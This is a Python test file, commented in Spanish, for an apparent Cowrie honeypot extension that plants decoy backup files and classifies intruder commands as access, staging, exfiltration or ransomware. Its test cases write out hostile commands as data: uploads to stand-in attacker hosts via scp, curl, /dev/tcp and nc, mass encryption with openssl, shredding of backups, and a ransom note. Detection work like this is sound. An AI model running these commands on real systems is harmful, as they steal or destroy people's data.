# SPDX-License-Identifier: AGPL-3.0-only
# Pruebas de la joya al final (sugardaddy_joya.py, copiado a shell/sd_joya.py).

from __future__ import annotations

import os
import unittest

os.environ.setdefault("COWRIE_HONEYPOT_DATA_PATH", "data")
os.environ.setdefault("COWRIE_SHELL_FILESYSTEM", "src/cowrie/data/fs.pickle")

from cowrie.core import sugardaddy_fs as sf  # noqa: E402
from cowrie.shell import sd_joya as joya  # noqa: E402
from cowrie.shell.protocol import HoneyPotInteractiveProtocol  # noqa: E402
from cowrie.test.eventcapture import capture_events, events_of  # noqa: E402
from cowrie.test.fake_server import FakeAvatar, FakeServer  # noqa: E402
from cowrie.test.fake_transport import FakeTransport  # noqa: E402

from test_sugardaddy_fs import arbol_con_nota  # noqa: E402

A_NAME, A_SIZE, A_CONTENTS = 0, 4, 7


class ClasificarTests(unittest.TestCase):
    def test_lo_que_hace_con_la_joya(self) -> None:
        casos = {
            "cat /srv/backups/nominas_2026.csv": "access",
            "ls -la /srv/backups": "access",
            "cp /srv/backups/crm_clientes_2026-11.sql /tmp/": "access",
            "tar czf /tmp/x.tgz /srv/backups": "staging",
            "base64 /srv/backups/nominas_2026.csv": "staging",
            "scp /srv/backups/crm_clientes_2026-11.sql evil@198.51.100.7:/loot/": "exfiltration",
            "curl -T /srv/backups/nominas_2026.csv https://drop.example.net/up": "exfiltration",
            "cat /srv/backups/crm_clientes_2026-11.sql > /dev/tcp/198.51.100.7/9001": "exfiltration",
            "rclone copy /srv/backups remote:loot": "exfiltration",
            "openssl enc -aes-256-cbc -in /srv/backups/nominas_2026.csv -out x.enc -k p": "ransomware",
            "rm -rf /srv/backups": "ransomware",
            "shred -u /var/backups/*": "ransomware",
            "find / -name '*.sql' -exec openssl enc -aes-256-cbc -in {} -out {}.enc \;": "ransomware",
            "mv /home/a/doc.pdf /home/a/doc.pdf.locked": "ransomware",
            "echo 'Your files are encrypted. Pay 0.5 bitcoin' > /root/README.txt": "ransomware",
        }
        for linea, quiero in casos.items():
            self.assertEqual(joya.clasificar(linea), quiero, linea)

    def test_lo_que_no_es(self) -> None:
        for linea in ("ls -la /tmp", "cat /etc/passwd", "rm /tmp/x.txt", "tar czf a.tgz /home/u", "echo hola", ""):
            self.assertIsNone(joya.clasificar(linea), linea)

    def test_destino(self) -> None:
        self.assertEqual(joya.destino("scp f evil@198.51.100.7:/loot/"), "198.51.100.7")
        self.assertEqual(joya.destino("curl -T f https://drop.example.net/up"), "https://drop.example.net/up")
        self.assertEqual(joya.destino("nc 198.51.100.7 4444 < f"), "198.51.100.7:4444")
        self.assertEqual(joya.destino("cat f > /dev/tcp/198.51.100.7/9001"), "198.51.100.7:9001")
        self.assertEqual(joya.destino("tar czf x f"), "")


class PlantarTests(unittest.TestCase):
    def setUp(self) -> None:
        os.environ["SD_COWRIE_SEMILLA"] = "semilla-joya"
        sf.reiniciar()

    def tearDown(self) -> None:
        for k in ("SD_COWRIE_SEMILLA", "COWRIE_HONEYPOT_SD_DEJAR_ACTUAR"):
            os.environ.pop(k, None)
        sf.reiniciar()

    def test_la_joya_esta_en_srv_backups_y_una_sola_vez(self) -> None:
        tree, _, _, _ = arbol_con_nota()
        sf.personalizar_arbol(tree)
        sf.personalizar_arbol(tree)
        srv = [h for h in tree[A_CONTENTS] if h[A_NAME] == "srv"]
        self.assertEqual(len(srv), 1)
        copias = [h for h in srv[0][A_CONTENTS] if h[A_NAME] == "backups"]
        self.assertEqual(len(copias), 1)
        ficheros = {h[A_NAME]: h for h in copias[0][A_CONTENTS]}
        self.assertEqual(set(ficheros), set(joya.FICHEROS))
        crm = ficheros["crm_clientes_2026-11.sql"]
        self.assertIn(b"INSERT INTO `clientes`", crm[A_CONTENTS])
        self.assertEqual(crm[A_SIZE], len(crm[A_CONTENTS]))
        self.assertIn(b"@example.com", crm[A_CONTENTS])

    def test_sin_dejar_actuar_no_hay_joya(self) -> None:
        os.environ["COWRIE_HONEYPOT_SD_DEJAR_ACTUAR"] = "no"
        sf.reiniciar()
        tree, _, _, _ = arbol_con_nota()
        sf.personalizar_arbol(tree)
        self.assertEqual([h for h in tree[A_CONTENTS] if h[A_NAME] == "srv"], [])


class ShellTests(unittest.TestCase):
    def setUp(self) -> None:
        sf.reiniciar()
        self.proto = HoneyPotInteractiveProtocol(FakeAvatar(FakeServer()))
        self.tr = FakeTransport("", "31337")
        self.proto.makeConnection(self.tr)
        self.eventos = capture_events(self.proto)

    def tearDown(self) -> None:
        self.proto.connectionLost()
        os.environ.pop("COWRIE_HONEYPOT_SD_DEJAR_ACTUAR", None)
        sf.reiniciar()

    def test_cada_orden_que_la_toca_deja_su_evento(self) -> None:
        self.proto.lineReceived(b"scp /srv/backups/nominas_2026.csv x@198.51.100.7:/l/\n")
        self.proto.lineReceived(b"id\n")
        ev = events_of(self.eventos, "cowrie.sugardaddy.joya")
        self.assertEqual(len(ev), 1)
        self.assertEqual((ev[0]["resultado"], ev[0]["destino"]), ("exfiltration", "198.51.100.7"))

    def test_sin_dejar_actuar_nada(self) -> None:
        os.environ["COWRIE_HONEYPOT_SD_DEJAR_ACTUAR"] = "no"
        sf.reiniciar()
        self.proto.lineReceived(b"rm -rf /srv/backups\n")
        self.assertEqual(events_of(self.eventos, "cowrie.sugardaddy.joya"), [])


if __name__ == "__main__":
    unittest.main()
